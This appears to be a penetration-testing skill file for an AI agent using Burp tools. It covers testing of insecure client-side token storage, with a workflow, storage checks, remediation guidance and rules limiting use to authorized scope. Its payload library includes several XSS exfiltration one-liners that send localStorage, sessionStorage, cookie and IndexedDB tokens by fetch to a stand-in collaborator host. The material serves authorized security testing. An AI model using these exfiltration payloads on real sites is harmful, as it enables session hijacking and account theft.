---
skill: insecure-token-storage
name: Insecure Token Storage Testing
version: 1.0.0
category: session
severity: high
owasp: [A07:2021]
cwe: [CWE-522, CWE-922, CWE-1004]
tags: [vapt, session, token, storage, localstorage, cookie]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, sample_tokens, storage_locations]
outputs: [findings.json, poc/, evidence/]
---

# Insecure Token Storage

## Purpose
Detect tokens (JWT, access, refresh, session, API keys) stored
insecurely — localStorage, sessionStorage, non-HttpOnly cookies,
non-Secure cookies, URL params, response bodies, or client-readable
stores — enabling XSS exfiltration.

## When to Use
- Any app storing tokens client-side.
- SPA apps (React, Vue, Angular).
- Mobile apps (WebView localStorage).
- Any `localStorage.setItem('token', ...)`.
- Any cookie with token value.
- Any token in URL.

## Preconditions & Signals
- `localStorage.getItem('token')` in JS.
- `sessionStorage.getItem('token')`.
- `document.cookie` readable token.
- Token in URL `?token=`.
- Token in response body (vs Set-Cookie).
- `IndexedDB` token.
- `window.name` token.
- `ServiceWorker` cache token.

## Agent Workflow
1. **Enumerate tokens** — via `get_proxy_history`:
   - JWTs, session cookies, access tokens, refresh tokens, API keys.
2. **Identify storage locations**:
   - Cookie (`Set-Cookie` vs `document.cookie`).
   - `localStorage` (via browser / Playwright).
   - `sessionStorage`.
   - `IndexedDB`.
   - `window.name`.
   - URL (`?token=`, `#token=`).
   - Response body (`{"access_token": "..."}`).
   - JS variables (in-memory only — safer).
   - ServiceWorker cache.
   - HTTP cache.
3. **For each token, evaluate storage security**:
   - Cookie: `HttpOnly`? `Secure`? `SameSite`? `__Host-`?
   - localStorage: XSS-readable (any JS can read).
   - sessionStorage: XSS-readable (tab-scoped).
   - URL: leaked via Referer, history, logs.
   - Response body: if not immediately stored in HttpOnly cookie →
     JS-readable.
4. **Test XSS exfil chain**:
   - If XSS exists (see `10`/`11`/`12`), can the payload read the token
     from storage?
   - `localStorage.getItem('token')` — if token is there, XSS steals.
   - `document.cookie` — if token is in non-HttpOnly cookie, XSS steals.
5. **Test leakage**:
   - Referer: token in URL → leaked to external.
   - History: token in URL → history.
   - Logs: token in URL → logs.
6. **Test token lifetime**:
   - localStorage token persists across browser close (until cleared).
   - sessionStorage persists until tab close.
   - Cookie `Max-Age` / `Expires`.
7. **Test multiple tabs / windows**:
   - localStorage shared across tabs → XSS in one tab affects all.
   - sessionStorage per-tab → still XSS-readable in same tab.
8. **Test cross-origin**:
   - localStorage is origin-scoped → XSS on same origin reads.
   - Cookie with `Domain=.example.com` shared across subdomains.
9. **Confirm** — token readable by JS / leaked.
10. **Evidence** — storage dump, XSS chain PoC, Referer leak.

## Payload Library

**Storage locations to check**
```javascript
// Browser console on authenticated page
document.cookie
localStorage
sessionStorage
indexedDB.databases().then(console.log)
window.name
```

**localStorage token**
```javascript
localStorage.getItem('token')
localStorage.getItem('access_token')
localStorage.getItem('jwt')
localStorage.getItem('session')
```

**sessionStorage token**
```javascript
sessionStorage.getItem('token')
```

**document.cookie token**
```javascript
document.cookie
// If token readable here -> missing HttpOnly
```

**IndexedDB token**
```javascript
indexedDB.databases().then(dbs => {
  dbs.forEach(db => {
    indexedDB.open(db.name).onsuccess = e => {
      const tx = e.target.result.transaction(db.objectStoreNames, 'readonly');
      console.log(tx);
    };
  });
});
```

**window.name token**
```javascript
window.name
```

**URL token**
```
https://target/app?token=<jwt>
https://target/app#token=<jwt>
```
(Leak to Referer, history, logs.)

**Response body token**
```http
POST /login HTTP/1.1
Content-Type: application/json

{"username":"test@target.example","password":"..."}
```
Response:
```json
{"access_token":"<jwt>","refresh_token":"<jwt>"}
```
- If app then stores in localStorage → XSS-readable.
- If app stores in HttpOnly cookie → safe.

**XSS exfil chain — localStorage**
```javascript
// In XSS payload
fetch('https://COLLAB/?t=' + btoa(localStorage.getItem('token')));
```

**XSS exfil chain — sessionStorage**
```javascript
fetch('https://COLLAB/?t=' + btoa(sessionStorage.getItem('token')));
```

**XSS exfil chain — document.cookie**
```javascript
fetch('https://COLLAB/?c=' + btoa(document.cookie));
```

**XSS exfil chain — IndexedDB**
```javascript
indexedDB.open('auth').onsuccess = e => {
  const tx = e.target.result.transaction('tokens');
  tx.objectStore('tokens').getAll().onsuccess = e => {
    fetch('https://COLLAB/?t=' + btoa(JSON.stringify(e.target.result)));
  };
};
```

**Referer leak from URL token**
```html
<!-- Target page loads external resource -->
<script src="https://analytics.example.com/script.js"></script>
```
Check Referer: `https://target/app?token=<jwt>`.

**Cookie domain scope**
```http
Set-Cookie: token=<jwt>; Domain=.target.example; Path=/
```
- Readable on all subdomains.
- Subdomain XSS → token stolen.

**Cookie path scope**
```http
Set-Cookie: token=<jwt>; Path=/app
```
- Only sent to /app/*.
- Less exposure, but still if XSS on /app.

**Cookie without HttpOnly**
```http
Set-Cookie: token=<jwt>; Path=/; Secure; SameSite=Strict
```
- No `HttpOnly` → JS can read → XSS exfil.

**Cookie with HttpOnly**
```http
Set-Cookie: token=<jwt>; Path=/; HttpOnly; Secure; SameSite=Strict
```
- JS cannot read.
- XSS can still perform actions via CSRF (bypass CSRF tokens).

**Cookie without Secure**
```http
Set-Cookie: token=<jwt>; Path=/; HttpOnly; SameSite=Strict
```
- Sent over HTTP → interception.

**Cookie without SameSite**
```http
Set-Cookie: token=<jwt>; Path=/; HttpOnly; Secure
```
- Sent cross-site → CSRF risk.

**ServiceWorker cache**
```javascript
caches.keys().then(names => {
  names.forEach(name => {
    caches.open(name).then(cache => {
      cache.matchAll().then(responses => console.log(responses));
    });
  });
});
```

**In-memory token (safest)**
```javascript
// Token in JS variable, never persisted
let token = response.access_token;
// Refresh requires re-auth or refresh token (stored securely).
```
- Not accessible to other tabs.
- Lost on navigation / reload.
- Requires refresh token (cross-ref `74`).

**Storage comparison summary**
| Storage | XSS-readable | CSRF | Persistence | Recommended |
|---|---|---|---|---|
| `HttpOnly` cookie | No | Yes (unless `SameSite`) | Max-Age | Yes for session |
| `Secure` `SameSite=Strict` `HttpOnly` cookie | No | No | Max-Age | Best |
| `localStorage` | Yes | No | Persistent | Avoid |
| `sessionStorage` | Yes | No | Tab lifetime | Avoid |
| In-memory | No | No | Navigation | OK |
| URL | Yes (Referer) | N/A | History | Avoid |

## Detection & Validation
| Signal | Meaning |
|---|---|
| Token in localStorage | XSS exfil risk |
| Token in sessionStorage | XSS exfil risk |
| Token in document.cookie | Missing HttpOnly |
| Token in URL | Referer / history / logs leak |
| Token in response body without HttpOnly storage | XSS-readable |
| IndexedDB token | XSS-readable |
| window.name token | XSS-readable across navigations |
| ServiceWorker cache token | XSS-readable |
| HttpOnly cookie | Safe from JS |

## False Positives
- Token is intentionally JS-accessible (e.g., CSRF token read by JS).
- Token is short-lived and app has strong CSP.
- Token is non-sensitive (analytics ID).
- Token in-memory only (not persisted — good).
- WAF.

## Burp MCP Hooks
- `get_proxy_history` to capture token-bearing requests and responses.
- `send_http1_request` for each probe.
- `send_burp_collaborator` for XSS exfil OOB payloads.
- `get_burp_collaborator_interactions` to confirm exfil.
- Note: localStorage / sessionStorage / IndexedDB require browser
  context — use Playwright or Browser MCP if available. Burp alone
  cannot read client-side storage.

## Reporting
Token type, storage location, weakness (XSS-readable / Referer /
history), XSS chain if applicable, impact (session hijack), CVSS.

## Remediation
- Session token → `HttpOnly`, `Secure`, `SameSite=Strict` cookie
  (with `__Host-` prefix).
- Access token → `HttpOnly` cookie if possible; otherwise in-memory +
  refresh token.
- Refresh token → `HttpOnly` cookie (if browser app) or secure storage
  (mobile / server).
- Do not store tokens in localStorage / sessionStorage.
- Do not put tokens in URL.
- CSP to mitigate XSS.
- Short token lifetime.
- Rotate tokens.
- Consider BFF (Backend-for-Frontend) pattern — token never reaches
  browser.
- Use DPoP / mTLS for high-security APIs.
- Clear tokens on logout.

## Safety & Rules
- Authorized scope only.
- Use test accounts.
- Do not exfiltrate real tokens.
- Use canary tokens for XSS exfil.
- Stop at proof.
- Log every request.

## References
- OWASP ASVS V3.4
- CWE-522 / CWE-922 / CWE-1004
- OWASP: "HTML5 Security Cheat Sheet"
- Auth0: "Token storage"
- OWASP: "JWT Cheat Sheet"